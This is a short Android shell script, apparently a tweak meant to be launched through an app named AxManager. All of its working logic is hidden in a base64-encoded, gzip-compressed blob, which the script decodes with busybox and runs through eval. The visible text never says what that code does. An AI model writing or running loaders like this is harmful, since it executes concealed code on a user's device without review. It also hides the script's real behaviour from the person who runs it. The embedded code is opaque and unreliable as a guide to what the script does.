#!/system/bin/sh
tool="${AXERONDIR:?Jalankan skrip ini lewat AxManager}/bin/busybox"
encoded=$("$tool" base64 -d <<'PAYLOAD' | "$tool" gzip -dc
H4sIAAAAAAAC/5WRwUrDQBCG7/sUY2wJLTQpgqdSRA89iRUVPVgp02SajNnshuwWLOq7O02FmNqD
LnvYYf5/5tuZ05PYbZ2nMl6xiV2uVGnTjaZlyvW09z7ux8NPpdH5ZZJTUkyDXpuPI+fRU0xvFdfb
0S7YuEjbLFCJNYYSz9YsJT7qaiUdp6pqNn4NYd8tTAjhnbUlPKHJGC61hgemGh7PJCH32mZQkcnE
XaOBVxRrhiZUvIZnGDkIel2QAF4m4HMyCuR4ZA0jA+e/dYq0o0Z0gHNFelMCpggJCrV0nd/E89ks
CtWaW/iF+dbfUkk1Fw5Fab0t0bMDTzUWOdc/QdsZdyGlTTf7D7TqSPO/gDoqUAaahcrl0NndftWR
y2XF6EiSFwHwnnT8cTaAyaR5DweHdPfNjkHqezEwrBraFCuJU67kf1ygicJdBXKYqC/afhMVmgIA
AA==
PAYLOAD
) || exit 1
[ -n "$encoded" ] || exit 1
eval "$encoded"
